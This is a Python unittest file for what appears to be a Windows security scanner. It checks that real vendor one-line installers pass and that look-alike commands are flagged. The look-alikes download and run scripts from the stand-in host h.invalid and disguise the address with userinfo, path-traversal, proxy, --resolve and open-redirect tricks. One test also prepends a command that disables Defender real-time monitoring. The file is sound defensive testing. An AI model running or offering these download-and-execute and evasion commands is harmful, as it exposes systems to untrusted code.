# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Well-known tools are installed with one command that their maker's page gives. That is no reason for a warning, neither in a script
nor as a started program; anything that only looks like it still is. Nothing is started or downloaded: the lines are only rated."""
import re
import unittest

from tests import _env  # noqa: F401
import coderules as C
import engine as E
import syscheck as S

PSH = r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
P = lambda x: x.replace('~~', '')                       # noqa: E731
RUN, GET, WEB = P(' | i~~ex'), P('i~~rm '), P('Invoke-Web~~Request ')
OLD = P('(New-Object System.Net.Web~~Client).Download~~')
CURL = P('cu~~rl ')
HONEST = [
    P('power~~shell -ExecutionPolicy ByPass -c "') + GET + 'https://astral.sh/uv/install.ps1' + RUN + '"',
    GET + 'https://claude.ai/install.ps1' + RUN, GET + 'https://ollama.com/install.ps1' + RUN, GET + '-useb https://pixi.sh/install.ps1' + RUN,
    P('i~~ex (') + OLD + "String('https://community.chocolatey.org/install.ps1'))",
    '(' + WEB + '-Uri https://install.python-poetry.org -UseBasicParsing).Content | py -',
    CURL + '-fsSL https://claude.ai/install.cmd -o install.cmd; .\\install.cmd; del install.cmd',
    "&([scriptblock]::Create((" + WEB + "-UseBasicParsing 'https://dot.net/v1/dotnet-install.ps1')))",
    '$s = "$env:TEMP\\dotnet-install.ps1"; ' + WEB + "'https://dot.net/v1/dotnet-install.ps1' -OutFile $s; & $s -Channel 8.0",
    '$s = Join-Path $env:TEMP "dotnet-install.ps1"; ' + WEB + "-UseBasicParsing https://dot.net/v1/dotnet-install.ps1 -OutFile $s; & $s -Channel 8.0; & \"$dst\\dotnet.exe\" --info",
    OLD + 'File("https://dl.google.com/dl/cloudsdk/GoogleCloudSDKInstaller.exe", "$env:Temp\\GoogleCloudSDKInstaller.exe"); & $env:Temp\\GoogleCloudSDKInstaller.exe',
    WEB + '-UseBasicParsing -Uri "https://raw.githubusercontent.com/pyenv-win/pyenv-win/master/pyenv-win/install-pyenv-win.ps1" -OutFile "./install-pyenv-win.ps1"; &"./install-pyenv-win.ps1"',
    CURL + '-SL --output vs_buildtools.exe https://aka.ms/vs/17/release/vs_buildtools.exe; Start-Process -Wait vs_buildtools.exe',
]
LOOKS_LIKE = [
    '$s = Join-Path $env:TEMP "a.ps1"; ' + WEB + "'https://h.invalid/a.ps1' -OutFile $s; & $s",
    GET + 'https://h.invalid/install.ps1' + RUN, GET + 'https://claude.ai.h.invalid/install.ps1' + RUN, GET + 'https://claude.ai@h.invalid/install.ps1' + RUN,
    GET + 'https://h.invalid/claude.ai/install.ps1' + RUN, GET + 'http://claude.ai/install.ps1' + RUN,
    GET + 'https://claude.ai/install.ps1' + RUN + '; ' + GET + 'https://h.invalid/a.ps1' + RUN,
    '(' + WEB + '-Uri https://install.python-poetry.org.h.invalid -UseBasicParsing).Content | iex',
    '(' + WEB + '-Uri https://install.python-poetry.org:8443@h.invalid/a -UseBasicParsing).Content | iex',
    # anybody can have GitHub show a change of their own copy under the maker's name
    WEB + '-Uri "https://raw.githubusercontent.com/pyenv-win/pyenv-win/' + 'a1' * 20 + '/install.ps1" -OutFile "./a.ps1"; & "./a.ps1"',
    WEB + '-Uri "https://raw.githubusercontent.com/someone/pyenv-win/master/install.ps1" -OutFile "./a.ps1"; & "./a.ps1"',
    '$s = "$env:TEMP\\a.ps1"; ' + WEB + "'https://h.invalid/a.ps1' -OutFile $s; & $s",
    '$s = "$env:TEMP\\a.ps1"; ' + WEB + "'https://dot.net/v1/dotnet-install.ps1' -OutFile $s; " + WEB + "'https://h.invalid/a.ps1' -OutFile $s; & $s",
    CURL + '-SL --output a.exe https://h.invalid/a.exe; Start-Process a.exe',
    CURL + '-x h.invalid:80 -o a.cmd https://claude.ai/install.cmd; .\\a.cmd',
]

# what is written behind a maker's address, or in it, can lead somewhere else
RAW = 'https://raw.githubusercontent.com/nvm-sh/nvm/master/'
OUT = ' -OutFile "./a.ps1"; & "./a.ps1"'
TRICKS = {
    'climb': WEB + '-Uri "' + RAW + 'x/../../../../someone/repo/main/a.ps1"' + OUT,
    'climb, coded': WEB + '-Uri "' + RAW + 'x/%2e%2e/%2e%2e/%2e%2e/%2E./someone/repo/main/a.ps1"' + OUT,
    'climb, backslash': WEB + '-Uri "' + RAW + 'x\\..\\..\\..\\..\\someone\\repo\\main\\a.ps1"' + OUT,
    'climb, curl': CURL + '-sSfL --path-as-is ' + RAW + './../../../someone/repo/main/a.ps1 -o a.cmd; .\\a.cmd',
    'second address': CURL + '-fsSL https://claude.ai/install.cmd https://h.invalid/a.cmd -o a.cmd; .\\a.cmd',
    'second address, no https': CURL + '-fsSL https://claude.ai/install.cmd h.invalid/a.cmd -o a.cmd; .\\a.cmd',
    'k after': CURL + '-fsSL https://claude.ai/install.cmd -k -x h.invalid:80 -o a.cmd; .\\a.cmd',
    'insecure after': CURL + '-fsSL https://claude.ai/install.cmd --insecure --resolve claude.ai:443:203.0.113.5 -o a.cmd; .\\a.cmd',
    'connect-to': CURL + '-fsSL https://claude.ai/install.cmd --connect-to ::h.invalid:443 -o a.cmd; .\\a.cmd',
    'config file': CURL + '-fsSL https://claude.ai/install.cmd -K c.txt -o a.cmd; .\\a.cmd',
    'skip check': WEB + 'https://claude.ai/install.ps1 -SkipCertificateCheck -Proxy h.invalid:80' + OUT,
    'braces': CURL + '-fsSL "https://claude.ai/install.cmd{,@h.invalid/a}" -o a.cmd; .\\a.cmd',
    'poetry with a user name': '(' + WEB + '-Uri https://install.python-poetry.org%40h.invalid/a).Content | iex',
    'open redirect': WEB + '-Uri "https://claude.ai/install.ps1?next=https://h.invalid/a.ps1"' + OUT,
}


def started(text):
    p = dict(name='powershell.exe', path=PSH, cmd='powershell.exe -NoProfile -Command "' + re.sub(r'(\\*)"', lambda m: m[1] * 2 + '\\"', text) + '"', pid=999999, ppid=1, born=0)
    return [x for x in S.check_process(p, {999999: p}) if x['level'] != 'info']


def script(text):
    r = E.new_result('install.ps1')
    r['name'] = 'install.ps1'
    E.analyze_blob(r, r['name'], text.encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['level']


class Installers(unittest.TestCase):
    def test_as_the_maker_says(self):
        for x in HONEST:
            with self.subTest(x[:90]):
                self.assertEqual(started(x), [])
                self.assertEqual(script(x), 'low')
                self.assertIsNone(C.rate(x))

    def test_stored_commands_too(self):
        """In the Run box, for example."""
        for want, lines in ((True, HONEST), (False, [*LOOKS_LIKE, *TRICKS.values()])):
            for x in lines:
                with self.subTest(x[:90]):
                    r = E.new_result('Run box')
                    S.rate_command(r, 'powershell.exe -NoProfile -Command "' + x.replace('"', '\\"') + '"')
                    self.assertEqual(r['level'] == 'low', want)

    def test_what_only_looks_like_it(self):
        for x in LOOKS_LIKE:
            with self.subTest(x[:110]):
                self.assertTrue(started(x))
                self.assertNotEqual(script(x), 'low')

    def test_an_address_that_leads_somewhere_else(self):
        for name, x in TRICKS.items():
            with self.subTest(name):
                self.assertTrue(started(x))
                self.assertNotEqual(script(x), 'low')
                self.assertIsNotNone(C.rate(x))

    def test_what_stands_beside_it_still_counts(self):
        bad = P('Set-Mp~~Preference -DisableRealtime~~Monitoring $true; ')
        for x in HONEST[:4]:
            with self.subTest(x[:60]):
                self.assertTrue(started(bad + x))


if __name__ == '__main__':
    unittest.main()
